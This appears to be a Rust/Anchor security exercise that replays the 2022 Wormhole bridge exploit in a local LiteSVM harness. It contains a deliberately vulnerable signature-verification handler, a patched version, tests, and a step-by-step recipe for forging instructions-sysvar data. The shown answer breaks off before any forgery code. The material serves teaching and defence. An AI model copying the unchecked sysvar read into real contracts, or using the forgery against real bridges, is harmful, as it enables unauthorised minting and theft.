# Problem 1328: Wormhole Replay, the Fake Instructions Sysvar

- **Difficulty:** Hard
- **Topics:** Anchor, incident replay, instruction introspection, instructions sysvar layout, account validation, bridge, LiteSVM
- **Source:** Original. Post-mortem analyses:
  [Kudelski: Quick analysis of the Wormhole attack](https://kudelskisecurity.com/research/quick-analysis-of-the-wormhole-attack)
  and [Halborn: Explained, the Wormhole hack](https://halborn.com/explained-the-wormhole-hack-february-2022/).
  The sysvar API: [`solana-instructions-sysvar`](https://docs.rs/solana-instructions-sysvar/3.0.1/solana_instructions_sysvar/).

## Real-world context

**From security reviews:** The crytic/solana-lints collection (the Sealevel Attacks lints) includes lints for arbitrary CPI, bump seeds, closing accounts, owner checks, signers, sysvars and type cosplay ([crytic/solana-lints](https://github.com/crytic/solana-lints)).

A program that reads another instruction of its own transaction must first prove that the account it reads is
the real instructions sysvar. Reviewers of Solana bridges, exchanges and vaults look for exactly this check, and the
Wormhole loss of February 2022 is the textbook case of what happens without it.

## Problem

**What happened.** On 2 February 2022 an attacker minted 120,000 wrapped ETH on Solana without any ETH being
locked on Ethereum. The Solana side of the Wormhole bridge accepted guardian signatures in two steps: a
signature-checking instruction ran first in the transaction, and then the bridge's `verify_signatures`
instruction looked **back** at the previous instruction through the *instructions sysvar* to learn what had been
verified. It read that account with `load_instruction_at`, a deprecated function that never checks the account's
address. The attacker passed a fake account holding forged data instead of the real sysvar; every signature in the
signature set was marked verified, `post_vaa` saw a quorum, and the mint went through. Amounts and code
below are simplified (and the replay is built so that the tests need no native signature program), but the
mechanism is the same.

**The simplified bridge.** Three guardians stand for the real guardian set (quorum `QUORUM` = 2). A guardian
"signs" a statement by signing a transaction that carries the instruction `attest(target)` of this program, a
no-op whose only meaning is the guardians listed (as signers) in its account list. Then:

- `post_transfer(id, amount, recipient)`: anyone creates a `PendingTransfer` (PDA seeds
  `[b"transfer", id.to_le_bytes()]`) that asks to mint `amount` wrapped tokens to the token account `recipient`.
- `verify_signatures`: reads the **previous instruction** of the running transaction out of the `instructions`
  account and marks a guardian as verified when that instruction (1) belongs to this program, (2) is exactly
  `attest(target = this transfer's address)` and (3) lists the guardian as a **signer**. This is the vulnerable
  handler: it never checks the address of the `instructions` account.
- `verify_signatures_patched`: the same handler with one extra check (the account must be the real instructions
  sysvar). It is given so that the tests can show what the fix changes.
- `complete_transfer`: mints `amount` to the recipient when at least `QUORUM` guardians are verified, once.

**The instructions sysvar layout** (all integers little-endian), for a transaction with `N` instructions:

```text
u16 N
u16 offset[0..N]        byte offset of each instruction, from the start of the account data
then, for each instruction (at its offset):
    u16 A                          number of accounts
    A times: u8 flags, 32 bytes    flags: bit 0 = is_signer, bit 1 = is_writable; then the pubkey
    32 bytes                       program id
    u16 D                          data length
    D bytes                        data
u16 current                        index of the instruction that is running (the last two bytes)
```

**Your job.** Write the two client-side functions below (the program itself is given and stays as it is).

1. `serialize_instructions(instructions, current_index) -> Vec<u8>`: writes the layout above by hand. The tests
   compare it byte for byte with the serialization the Solana runtime builds.
2. `attack(kit) -> Attack`: the forgery. `Attack::fake_sysvar_data` are the bytes that the harness puts into the
   account `kit.fake_sysvar` (an account owned by a program of the attacker; a real attacker deploys a tiny
   program that writes any bytes into an account it owns). `Attack::steps` are instructions that the harness sends
   one by one, each as its own transaction signed by the attacker only (no guardian key is ever available):
   `post_transfer` for `FORGED_AMOUNT` (120,000 tokens with 8 decimals) to `kit.attacker_token` with id
   `kit.transfer_id`, then `verify_signatures` passing `kit.fake_sysvar` as `instructions`, then
   `complete_transfer`. The fake data must describe a transaction of **two** instructions: instruction 0 is a
   ghost `attest(target = the transfer)` listing all three guardians as signers, instruction 1 is the
   `verify_signatures` instruction of step 2 itself, and `current` is 1. Neither is executed: they only have to
   look right to the parser.

Errors you will see in the tests (the program's own start at 6000): `MalformedSysvar` 6000,
`NoPreviousInstruction` 6001, `NotAnAttestation` 6002, `NotTheInstructionsSysvar` 6003, `NoQuorum` 6004,
`AlreadyCompleted` 6005.

## Examples

```text
serialize_instructions(&[], 0)               -> 00 00 00 00
serialize_instructions(&[ix], 0) for an instruction with program P, no accounts and data [7]
  -> 01 00 | 04 00 | 00 00 | P (32 bytes) | 01 00 | 07 | 00 00
     count    offset  A = 0   program id     D = 1    data  current
an account meta that is a signer and writable is the flag byte 03, a signer only 01, writable only 02

the attack, as the tests run it (the attacker holds 0 wrapped tokens and no guardian signs anything):
  step 1  post_transfer(id, 12_000_000_000_000, attacker_token)
  step 2  verify_signatures(bridge, transfer, instructions = FAKE)    -> verified = [true, true, true]
  step 3  complete_transfer(...)                                      -> 12_000_000_000_000 minted
  step 3 again                                                        -> AlreadyCompleted (6005)
  step 2 with verify_signatures_patched                               -> NotTheInstructionsSysvar (6003)
  step 2 with the REAL instructions sysvar                            -> NoPreviousInstruction (6001)
```

## Constraints

- `fake_sysvar_data` is built from instructions, not pasted as a hex literal: the tests use other ids and keys.
- The attacker signs nothing on behalf of a guardian, and `steps` contains no `attest` instruction that is sent.
- Do not change the program, the accounts, the error codes or the tests.

## Hints

1. Build the bodies first (each is `2 + 33 * A + 32 + 2 + D` bytes long), then write `N`, the offsets
   (the first body starts at `2 + 2 * N`) and the bodies, and finish with `current`.
2. The ghost instruction needs `program_id = crate::ID`, the guardians as `AccountMeta::new_readonly(key, true)`
   and the data `instruction::Attest { target }.data()`: the handler compares the data byte for byte.
3. Instruction 1 of the fake data must be the very instruction you return as step 2 (call `.clone()`), so build
   `verify_signatures` before you serialize.

## Starter code

Write your code in [`anchor/practice/p1328_wormhole_sysvar_spoof_replay/src/lib.rs`](../anchor/practice/p1328_wormhole_sysvar_spoof_replay/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1328_wormhole_sysvar_spoof_replay/Cargo.toml
cargo test -p p1328_wormhole_sysvar_spoof_replay_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::{self, Mint, MintTo, Token, TokenAccount};

declare_id!("DzFeW1fH3ECnsZh46T8VRD4GVPkdT7zj6bpwyRJEmkXq");

/// Guardians of the simplified bridge (the real one had 19).
pub const GUARDIANS: usize = 3;
/// Verified guardians needed to complete a transfer.
pub const QUORUM: usize = 2;
/// 120,000 wrapped tokens with 8 decimals.
pub const FORGED_AMOUNT: u64 = 12_000_000_000_000;
/// The address of the real instructions sysvar.
pub const INSTRUCTIONS_SYSVAR: Pubkey = pubkey!("Sysvar1nstructions1111111111111111111111111");

#[program]
pub mod p1328_wormhole_sysvar_spoof_replay {
    use super::*;

    pub fn initialize(ctx: Context<Initialize>, guardians: [Pubkey; GUARDIANS]) -> Result<()> {
        ctx.accounts.bridge.set_inner(Bridge {
            guardians,
            wrapped_mint: ctx.accounts.wrapped_mint.key(),
        });
        Ok(())
    }

    /// Anyone may post a transfer; only guardians' attestations make it count.
    pub fn post_transfer(
        ctx: Context<PostTransfer>,
        id: u64,
        amount: u64,
        recipient: Pubkey,
    ) -> Result<()> {
        ctx.accounts.transfer.set_inner(PendingTransfer {
            id,
            amount,
            recipient,
            verified: [false; GUARDIANS],
            completed: false,
        });
        Ok(())
    }

    /// A statement by the guardians that sign it: they are listed (as signers) in `remaining_accounts`.
    /// The instruction does nothing itself; `verify_signatures` looks for it in the transaction.
    pub fn attest(_ctx: Context<Attest>, target: Pubkey) -> Result<()> {
        // Only the instruction data matters: `verify_signatures` compares it with the transfer's address.
        let _ = target;
        Ok(())
    }

    /// Marks the guardians that signed the previous instruction of this transaction.
    pub fn verify_signatures(ctx: Context<VerifySignatures>) -> Result<()> {
        let data = ctx.accounts.instructions.try_borrow_data()?;
        record_attestation(&ctx.accounts.bridge, &mut ctx.accounts.transfer, &data)
    }

    /// The same handler after the fix.
    pub fn verify_signatures_patched(ctx: Context<VerifySignatures>) -> Result<()> {
        require_keys_eq!(
            ctx.accounts.instructions.key(),
            INSTRUCTIONS_SYSVAR,
            BridgeError::NotTheInstructionsSysvar
        );
        let data = ctx.accounts.instructions.try_borrow_data()?;
        record_attestation(&ctx.accounts.bridge, &mut ctx.accounts.transfer, &data)
    }

    pub fn complete_transfer(ctx: Context<CompleteTransfer>) -> Result<()> {
        let transfer = &mut ctx.accounts.transfer;
        require!(!transfer.completed, BridgeError::AlreadyCompleted);
        let votes = transfer.verified.iter().filter(|v| **v).count();
        require!(votes >= QUORUM, BridgeError::NoQuorum);
        transfer.completed = true;
        let seeds: &[&[u8]] = &[b"mint_auth", &[ctx.bumps.mint_auth]];
        token::mint_to(
            CpiContext::new_with_signer(
                ctx.accounts.token_program.key(),
                MintTo {
                    mint: ctx.accounts.wrapped_mint.to_account_info(),
                    to: ctx.accounts.recipient_token.to_account_info(),
                    authority: ctx.accounts.mint_auth.to_account_info(),
                },
                &[seeds],
            ),
            transfer.amount,
        )
    }
}

/// What `verify_signatures` learns from one instruction of the sysvar data.
struct SysvarInstruction {
    program_id: Pubkey,
    signers: Vec<Pubkey>,
    data: Vec<u8>,
}

fn bytes_at(data: &[u8], at: usize, len: usize) -> Result<&[u8]> {
    let end = at.checked_add(len).ok_or(BridgeError::MalformedSysvar)?;
    Ok(data.get(at..end).ok_or(BridgeError::MalformedSysvar)?)
}

fn u16_at(data: &[u8], at: usize) -> Result<u16> {
    let bytes = bytes_at(data, at, 2)?;
    Ok(u16::from_le_bytes([bytes[0], bytes[1]]))
}

fn key_at(data: &[u8], at: usize) -> Result<Pubkey> {
    Ok(Pubkey::try_from(bytes_at(data, at, 32)?).map_err(|_| BridgeError::MalformedSysvar)?)
}

/// The index of the running instruction: the last two bytes of the sysvar data.
fn current_index(data: &[u8]) -> Result<u16> {
    let at = data
        .len()
        .checked_sub(2)
        .ok_or(BridgeError::MalformedSysvar)?;
    u16_at(data, at)
}

/// Reads instruction `index` out of the sysvar data (see the layout in the statement).
fn instruction_at(data: &[u8], index: u16) -> Result<SysvarInstruction> {
    require!(index < u16_at(data, 0)?, BridgeError::MalformedSysvar);
    let start = usize::from(u16_at(data, 2 + 2 * usize::from(index))?);
    let accounts = usize::from(u16_at(data, start)?);
    let mut at = start + 2;
    let mut signers = Vec::new();
    for _ in 0..accounts {
        let flags = bytes_at(data, at, 1)?[0];
        if flags & 1 != 0 {
            signers.push(key_at(data, at + 1)?);
        }
        at += 33;
    }
    let program_id = key_at(data, at)?;
    let len = usize::from(u16_at(data, at + 32)?);
    let payload = bytes_at(data, at + 34, len)?.to_vec();
    Ok(SysvarInstruction {
        program_id,
        signers,
        data: payload,
    })
}

fn record_attestation(
    bridge: &Bridge,
    transfer: &mut Account<PendingTransfer>,
    sysvar_data: &[u8],
) -> Result<()> {
    let current = current_index(sysvar_data)?;
    require!(current > 0, BridgeError::NoPreviousInstruction);
    let previous = instruction_at(sysvar_data, current - 1)?;
    require_keys_eq!(
        previous.program_id,
        crate::ID,
        BridgeError::NotAnAttestation
    );
    let target = transfer.key();
    require!(
        previous.data == instruction::Attest { target }.data(),
        BridgeError::NotAnAttestation
    );
    for (verified, guardian) in transfer.verified.iter_mut().zip(&bridge.guardians) {
        if previous.signers.contains(guardian) {
            *verified = true;
        }
    }
    Ok(())
}

#[derive(Accounts)]
pub struct Initialize<'info> {
    #[account(
        init,
        payer = payer,
        space = 8 + Bridge::INIT_SPACE,
        seeds = [b"bridge"],
        bump
    )]
    pub bridge: Account<'info, Bridge>,
    pub wrapped_mint: Account<'info, Mint>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(id: u64)]
pub struct PostTransfer<'info> {
    #[account(
        init,
        payer = payer,
        space = 8 + PendingTransfer::INIT_SPACE,
        seeds = [b"transfer", id.to_le_bytes().as_ref()],
        bump
    )]
    pub transfer: Account<'info, PendingTransfer>,
    #[account(mut)]
    pub payer: Signer<'info>,
    pub system_program: Program<'info, System>,
}

/// The guardians are the `remaining_accounts` (signers).
#[derive(Accounts)]
pub struct Attest {}

#[derive(Accounts)]
pub struct VerifySignatures<'info> {
    #[account(seeds = [b"bridge"], bump)]
    pub bridge: Account<'info, Bridge>,
    #[account(mut)]
    pub transfer: Account<'info, PendingTransfer>,
    /// CHECK: the instructions sysvar; the handler reads the previous instruction out of its data.
    pub instructions: UncheckedAccount<'info>,
}

#[derive(Accounts)]
pub struct CompleteTransfer<'info> {
    #[account(seeds = [b"bridge"], bump, has_one = wrapped_mint)]
    pub bridge: Account<'info, Bridge>,
    #[account(mut)]
    pub transfer: Account<'info, PendingTransfer>,
    #[account(mut)]
    pub wrapped_mint: Account<'info, Mint>,
    #[account(mut, address = transfer.recipient, token::mint = wrapped_mint)]
    pub recipient_token: Account<'info, TokenAccount>,
    /// CHECK: PDA that is the mint authority of the wrapped mint; it only signs the mint.
    #[account(seeds = [b"mint_auth"], bump)]
    pub mint_auth: UncheckedAccount<'info>,
    pub token_program: Program<'info, Token>,
}

#[account]
#[derive(InitSpace)]
pub struct Bridge {
    pub guardians: [Pubkey; GUARDIANS],
    pub wrapped_mint: Pubkey,
}

#[account]
#[derive(InitSpace)]
pub struct PendingTransfer {
    pub id: u64,
    pub amount: u64,
    /// The token account that receives the wrapped tokens.
    pub recipient: Pubkey,
    /// `verified[i]` is true once guardian `i` has been seen as a signer of an attestation.
    pub verified: [bool; GUARDIANS],
    pub completed: bool,
}

#[error_code]
pub enum BridgeError {
    #[msg("the instructions sysvar data is malformed")]
    MalformedSysvar,
    #[msg("verify_signatures must come after an attestation in the transaction")]
    NoPreviousInstruction,
    #[msg("the previous instruction is not an attestation of this transfer")]
    NotAnAttestation,
    #[msg("the account is not the instructions sysvar")]
    NotTheInstructionsSysvar,
    #[msg("fewer than QUORUM guardians are verified")]
    NoQuorum,
    #[msg("the transfer was already completed")]
    AlreadyCompleted,
}

/// What the attacker has to work with.
#[derive(Clone, Debug)]
pub struct Kit {
    /// Pays the fees and signs every step.
    pub attacker: Pubkey,
    /// The attacker's token account of the wrapped mint; it will receive the forged mint.
    pub attacker_token: Pubkey,
    /// An address that the harness fills with `Attack::fake_sysvar_data` before step 1.
    pub fake_sysvar: Pubkey,
    pub bridge: Pubkey,
    pub wrapped_mint: Pubkey,
    pub mint_auth: Pubkey,
    /// Public: they are stored in the `Bridge` account.
    pub guardians: [Pubkey; GUARDIANS],
    /// An id that no transfer uses yet.
    pub transfer_id: u64,
}

/// The attacker's plan.
#[derive(Clone, Debug)]
pub struct Attack {
    /// The bytes of the fake instructions-sysvar account.
    pub fake_sysvar_data: Vec<u8>,
    /// Sent in order, one transaction each, signed by the attacker only.
    pub steps: Vec<Instruction>,
}

/// The address of the pending transfer with this id.
pub fn transfer_address(id: u64) -> Pubkey {
    Pubkey::find_program_address(&[b"transfer", &id.to_le_bytes()], &crate::ID).0
}

/// The instructions sysvar data of a transaction made of `instructions`, while instruction `current_index` runs.
pub fn serialize_instructions(instructions: &[Instruction], current_index: u16) -> Vec<u8> {
    todo!("Write your solution here")
}

/// The forgery: the fake sysvar bytes and the three steps (`post_transfer`, `verify_signatures`, `complete_transfer`).
pub fn attack(kit: &Kit) -> Attack {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::solana_program::sysvar::instructions::{
        construct_instructions_data, BorrowedAccountMeta, BorrowedInstruction,
    };
    use anchor_lang::{AccountDeserialize, Discriminator};
    use test_utils::token::{get_spl_account, spl_token, CreateAssociatedTokenAccount, CreateMint};
    use test_utils::*;

    const SYSTEM: Pubkey = anchor_lang::system_program::ID;

    struct World {
        svm: LiteSVM,
        payer: Keypair,
        guardians: [Keypair; GUARDIANS],
        mint: Pubkey,
        attacker: Keypair,
        attacker_token: Pubkey,
        alice_token: Pubkey,
    }

    fn bridge_address() -> Pubkey {
        Pubkey::find_program_address(&[b"bridge"], &ID).0
    }

    fn mint_auth() -> Pubkey {
        Pubkey::find_program_address(&[b"mint_auth"], &ID).0
    }

    /// An initialized bridge: three guardians, a wrapped mint (8 decimals) whose authority is the bridge PDA,
    /// and token accounts for the attacker and for Alice.
    fn world() -> World {
        let (mut svm, payer) = test_utils::setup!(ID);
        let mint = CreateMint::new(&mut svm, &payer)
            .authority(&mint_auth())
            .decimals(8)
            .send()
            .expect("wrapped mint");
        let guardians = [Keypair::new(), Keypair::new(), Keypair::new()];
        let keys = [
            guardians[0].pubkey(),
            guardians[1].pubkey(),
            guardians[2].pubkey(),
        ];
        let ix = Instruction {
            program_id: ID,
            accounts: accounts::Initialize {
                bridge: bridge_address(),
                wrapped_mint: mint,
                payer: payer.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::Initialize { guardians: keys }.data(),
        };
        send(&mut svm, &payer, &[ix], &[]).expect("initialize");
        let attacker = funded_keypair(&mut svm, 1_000_000_000);
        let attacker_token = CreateAssociatedTokenAccount::new(&mut svm, &payer, &mint)
            .owner(&attacker.pubkey())
            .send()
            .expect("attacker token account");
        let alice = Pubkey::new_unique();
        let alice_token = CreateAssociatedTokenAccount::new(&mut svm, &payer, &mint)
            .owner(&alice)
            .send()
            .expect("alice token account");
        World {
            svm,
            payer,
            guardians,
            mint,
            attacker,
            attacker_token,
            alice_token,
        }
    }

    fn kit(w: &World, transfer_id: u64) -> Kit {
        Kit {
            attacker: w.attacker.pubkey(),
            attacker_token: w.attacker_token,
            fake_sysvar: Pubkey::new_unique(),
            bridge: bridge_address(),
            wrapped_mint: w.mint,
            mint_auth: mint_auth(),
            guardians: [
                w.guardians[0].pubkey(),
                w.guardians[1].pubkey(),
                w.guardians[2].pubkey(),
            ],
            transfer_id,
        }
    }

    fn token_balance(svm: &LiteSVM, account: Pubkey) -> u64 {
        get_spl_account::<spl_token::state::Account>(svm, &account)
            .expect("token account")
            .amount
    }

    fn supply(w: &World) -> u64 {
        get_spl_account::<spl_token::state::Mint>(&w.svm, &w.mint)
            .expect("mint")
            .supply
    }

    fn transfer(svm: &LiteSVM, id: u64) -> PendingTransfer {
        let account = svm.get_account(&transfer_address(id)).expect("transfer");
        PendingTransfer::try_deserialize(&mut account.data.as_slice()).expect("a PendingTransfer")
    }

    /// Plants the attack's fake account, as a real attacker's own program would write it.
    fn plant_fake_sysvar(w: &mut World, kit: &Kit, attack: &Attack) {
        put_account(
            &mut w.svm,
            kit.fake_sysvar,
            Pubkey::new_unique(),
            attack.fake_sysvar_data.clone(),
        );
    }

    /// Sends every step as its own transaction signed by the attacker.
    fn run(w: &mut World, steps: &[Instruction]) -> Vec<TransactionResult> {
        steps
            .iter()
            .map(|ix| send(&mut w.svm, &w.attacker, std::slice::from_ref(ix), &[]))
            .collect()
    }

    fn signers_among(steps: &[Instruction], keys: &[Pubkey]) -> usize {
        steps
            .iter()
            .flat_map(|ix| &ix.accounts)
            .filter(|meta| meta.is_signer && keys.contains(&meta.pubkey))
            .count()
    }

    /// An honest transfer: post, then `attest` signed by `signers` followed by the real `verify_signatures`
    /// in one transaction, then complete.
    fn honest_transfer(
        w: &mut World,
        id: u64,
        amount: u64,
        signers: &[usize],
    ) -> Vec<TransactionResult> {
        let transfer = transfer_address(id);
        let post = Instruction {
            program_id: ID,
            accounts: accounts::PostTransfer {
                transfer,
                payer: w.payer.pubkey(),
                system_program: SYSTEM,
            }
            .to_account_metas(None),
            data: instruction::PostTransfer {
                id,
                amount,
                recipient: w.alice_token,
            }
            .data(),
        };
        let attest = Instruction {
            program_id: ID,
            accounts: signers
                .iter()
                .map(|i| AccountMeta::new_readonly(w.guardians[*i].pubkey(), true))
                .collect(),
            data: instruction::Attest { target: transfer }.data(),
        };
        let verify = Instruction {
            program_id: ID,
            accounts: accounts::VerifySignatures {
                bridge: bridge_address(),
                transfer,
                instructions: INSTRUCTIONS_SYSVAR,
            }
            .to_account_metas(None),
            data: instruction::VerifySignatures {}.data(),
        };
        let complete = Instruction {
            program_id: ID,
            accounts: accounts::CompleteTransfer {
                bridge: bridge_address(),
                transfer,
                wrapped_mint: w.mint,
                recipient_token: w.alice_token,
                mint_auth: mint_auth(),
                token_program: anchor_spl::token::ID,
            }
            .to_account_metas(None),
            data: instruction::CompleteTransfer {}.data(),
        };
        let guardian_keypairs: Vec<&Keypair> = signers.iter().map(|i| &w.guardians[*i]).collect();
        let results = vec![
            send(&mut w.svm, &w.payer, &[post], &[]),
            send(&mut w.svm, &w.payer, &[attest, verify], &guardian_keypairs),
            send(&mut w.svm, &w.payer, &[complete], &[]),
        ];
        results
    }

    #[test]
    fn the_serializer_matches_the_runtime_layout() {
        let program = Pubkey::new_unique();
        let (a, b, c, d) = (
            Pubkey::new_unique(),
            Pubkey::new_unique(),
            Pubkey::new_unique(),
            Pubkey::new_unique(),
        );
        let plain = Instruction::new_with_bytes(program, &[7], vec![]);
        let busy = Instruction::new_with_bytes(
            program,
            &[1, 2, 3, 4, 5, 6, 7, 8, 9, 10],
            vec![
                AccountMeta::new(a, true),
                AccountMeta::new_readonly(b, true),
                AccountMeta::new(c, false),
                AccountMeta::new_readonly(d, false),
            ],
        );
        let empty = Instruction::new_with_bytes(Pubkey::new_unique(), &[], vec![]);

        let ours = serialize_instructions(&[], 0);
        assert_eq!(
            ours,
            vec![0, 0, 0, 0],
            "no instructions: count 0 and current 0"
        );

        let ours = serialize_instructions(std::slice::from_ref(&plain), 0);
        let mut by_hand = vec![1, 0, 4, 0, 0, 0];
        by_hand.extend_from_slice(program.as_ref());
        by_hand.extend_from_slice(&[1, 0, 7, 0, 0]);
        assert_eq!(ours, by_hand);

        for (list, current) in [
            (vec![plain.clone(), busy.clone()], 1u16),
            (vec![busy.clone(), empty.clone(), plain.clone()], 2),
            (vec![empty.clone()], 0),
        ] {
            let borrowed: Vec<BorrowedInstruction> = list
                .iter()
                .map(|ix| BorrowedInstruction {
                    program_id: &ix.program_id,
                    accounts: ix
                        .accounts
                        .iter()
                        .map(|m| BorrowedAccountMeta {
                            pubkey: &m.pubkey,
                            is_signer: m.is_signer,
                            is_writable: m.is_writable,
                        })
                        .collect(),
                    data: &ix.data,
                })
                .collect();
            let mut expected = construct_instructions_data(&borrowed);
            let end = expected.len();
            expected[end - 2..].copy_from_slice(&current.to_le_bytes());
            assert_eq!(serialize_instructions(&list, current), expected);
        }
    }

    #[test]
    fn a_fake_sysvar_mints_wrapped_eth_without_a_single_guardian_signature() {
        let mut w = world();
        let kit = kit(&w, 77);
        let plan = attack(&kit);
        plant_fake_sysvar(&mut w, &kit, &plan);
        assert_eq!(token_balance(&w.svm, w.attacker_token), 0);

        for (i, result) in run(&mut w, &plan.steps).into_iter().enumerate() {
            result.unwrap_or_else(|e| panic!("step {} failed: {e:?}", i + 1));
        }

        assert_eq!(token_balance(&w.svm, w.attacker_token), FORGED_AMOUNT);
        assert_eq!(
            supply(&w),
            FORGED_AMOUNT,
            "nothing is locked on the other chain"
        );
        let done = transfer(&w.svm, 77);
        assert_eq!(done.verified, [true; GUARDIANS]);
        assert!(done.completed);
        assert_eq!(
            signers_among(&plan.steps, &kit.guardians),
            0,
            "no guardian signs anything in the attack"
        );
        assert_eq!(plan.steps.len(), 3);
    }

    #[test]
    fn the_forged_transfer_cannot_be_completed_twice() {
        let mut w = world();
        let kit = kit(&w, 78);
        let plan = attack(&kit);
        plant_fake_sysvar(&mut w, &kit, &plan);
        for result in run(&mut w, &plan.steps) {
            result.expect("the attack steps");
        }
        let again = send(&mut w.svm, &w.attacker, &plan.steps[2..3], &[]);
        assert_eq!(
            custom_error(&again),
            Some(u32::from(BridgeError::AlreadyCompleted))
        );
        assert_eq!(supply(&w), FORGED_AMOUNT);
    }

    #[test]
    fn the_patched_handler_rejects_the_same_forgery() {
        let mut w = world();
        let kit = kit(&w, 79);
        let plan = attack(&kit);
        plant_fake_sysvar(&mut w, &kit, &plan);
        let mut steps = plan.steps.clone();
        let at = steps
            .iter()
            .position(|ix| {
                ix.data
                    .starts_with(instruction::VerifySignatures::DISCRIMINATOR)
            })
            .expect("the plan has a verify_signatures step");
        steps[at].data = instruction::VerifySignaturesPatched {}.data();

        let results = run(&mut w, &steps[..=at]);
        assert!(results[..at].iter().all(|r| r.is_ok()));
        assert_eq!(
            custom_error(&results[at]),
            Some(u32::from(BridgeError::NotTheInstructionsSysvar))
        );
        assert_eq!(transfer(&w.svm, 79).verified, [false; GUARDIANS]);
        assert_eq!(supply(&w), 0);
    }

    #[test]
    fn the_real_instructions_sysvar_does_not_help_without_guardians() {
        let mut w = world();
        let kit = kit(&w, 80);
        let plan = attack(&kit);
        plant_fake_sysvar(&mut w, &kit, &plan);
        let mut steps = plan.steps.clone();
        let at = steps
            .iter()
            .position(|ix| {
                ix.data
                    .starts_with(instruction::VerifySignatures::DISCRIMINATOR)
            })
            .expect("the plan has a verify_signatures step");
        for meta in &mut steps[at].accounts {
            if meta.pubkey == kit.fake_sysvar {
                meta.pubkey = INSTRUCTIONS_SYSVAR;
            }
        }

        let results = run(&mut w, &steps[..=at]);
        assert!(results[..at].iter().all(|r| r.is_ok()));
        assert_eq!(
            custom_error(&results[at]),
            Some(u32::from(BridgeError::NoPreviousInstruction))
        );
        assert_eq!(supply(&w), 0);
    }

    #[test]
    fn honest_guardians_still_work_next_to_the_attack() {
        let mut w = world();
        let kit = kit(&w, 81);
        let plan = attack(&kit);
        plant_fake_sysvar(&mut w, &kit, &plan);
        for result in run(&mut w, &plan.steps) {
            result.expect("the attack steps");
        }

        // One guardian is not a quorum.
        let one = honest_transfer(&mut w, 1, 500_000_000, &[0]);
        assert!(one[0].is_ok() && one[1].is_ok());
        assert_eq!(
            custom_error(&one[2]),
            Some(u32::from(BridgeError::NoQuorum))
        );
        assert_eq!(transfer(&w.svm, 1).verified, [true, false, false]);

        // Two guardians sign a statement that the real sysvar shows.
        let two = honest_transfer(&mut w, 2, 500_000_000, &[0, 2]);
        for result in two {
            result.expect("honest transfer");
        }
        assert_eq!(transfer(&w.svm, 2).verified, [true, false, true]);
        assert_eq!(token_balance(&w.svm, w.alice_token), 500_000_000);
        assert_eq!(supply(&w), FORGED_AMOUNT + 500_000_000);
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** `verify_signatures` trusts bytes it finds in an account that the caller chose. The handler never
compares `instructions.key()` with the real sysvar address, so the caller can make up the whole "transaction
history": a ghost `attest` that lists every guardian as a signer, then the verifying instruction, with
`current = 1`. Nothing about the ghost is checked against the real transaction, so no signature is needed, and
`complete_transfer` mints against a quorum that never existed.

The fix is one comparison, done before any byte of the account is read: `require_keys_eq!(instructions.key(),
sysvar::instructions::ID)` (what `verify_signatures_patched` does; Solana's `load_instruction_at_checked`
and `load_current_index_checked` do the same check). In Anchor 1.x the usual way is an `address = ...`
constraint on the account, or a typed sysvar account.

The sysvar layout is the one the runtime writes (`construct_instructions_data`); writing it by hand also shows why
the program has to treat it as untrusted input when the address is not verified: it is just bytes with
attacker-chosen offsets.

**Rust concepts:** `u16::to_le_bytes`, `Vec<u8>` assembly with `extend_from_slice`, `Instruction` and
`AccountMeta` ([solana_instruction](https://docs.rs/anchor-lang/1.2.2/anchor_lang/solana_program/instruction/index.html)),
Anchor's generated `accounts::` and `instruction::` modules with `ToAccountMetas` and `InstructionData`,
`Pubkey::find_program_address`.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};
use anchor_spl::token::{self, Mint, MintTo, Token, TokenAccount};

declare_id!("DzFeW1fH3ECnsZh46T8VRD4GVPkdT7zj6bpwyRJEmkXq");

/// Guardians of the simplified bridge (the real one had 19).
pub const GUARDIANS: usize = 3;
/// Verified guardians needed to complete a transfer.
pub const QUORUM: usize = 2;
/// 120,000 wrapped tokens with 8 decimals.
pub const FORGED_AMOUNT: u64 = 12_000_000_000_000;
/// The address of the real instructions sysvar.
pub const INSTRUCTIONS_SYSVAR: Pubkey = pubkey!("Sysvar1nstructions1111111111111111111111111");

#[program]
pub mod p1328_wormhole_sysvar_spoof_replay {
    use super::*;

    pub fn initialize(ctx: Context<Initialize>, guardians: [Pubkey; GUARDIANS]) -> Result<()> {
        ctx.accounts.bridge.set_inner(Bridge {
            guardians,
            wrapped_mint: ctx.accounts.wrapped_mint.key(),
        });
        Ok(())
    }

    /// Anyone may post a transfer; only guardians' attestations make it count.
    pub fn post_transfer(
        ctx: Context<PostTransfer>,
        id: u64,
        amount: u64,
        recipient: Pubkey,
    ) -> Result<()> {
        ctx.accounts.transfer.set_inner(PendingTransfer {
            id,
            amount,
            recipient,
            verified: [false; GUARDIANS],
            completed: false,
        });
        Ok(())
    }

    /// A statement by the guardians that sign it: they are listed (as signers) in `remaining_accounts`.
    /// The instruction does nothing itself; `verify_signatures` looks for it in the transaction.
    pub fn attest(_ctx: Context<Attest>, target: Pubkey) -> Result<()> {
        // Only the instruction data matters: `verify_signatures` compares it with the transfer's address.
        let _ = target;
        Ok(())
    }

    /// Marks the guardians that signed the previous instruction of this transaction.
    pub fn verify_signatures(ctx: Context<VerifySignatures>) -> Result<()> {
        let data = ctx.accounts.instructions.try_borrow_data()?;
        record_attestation(&ctx.accounts.bridge, &mut ctx.accounts.transfer, &data)
    }

    /// The same handler after the fix.
    pub fn verify_signatures_patched(ctx: Context<VerifySignatures>) -> Result<()> {
        require_keys_eq!(
            ctx.accounts.instructions.key(),
            INSTRUCTIONS_SYSVAR,
            BridgeError::NotTheInstructionsSysvar
        );
        let data = ctx.accounts.instructions.try_borrow_data()?;
        record_attestation(&ctx.accounts.bridge, &mut ctx.accounts.transfer, &data)
    }

    pub fn complete_transfer(ctx: Context<CompleteTransfer>) -> Result<()> {
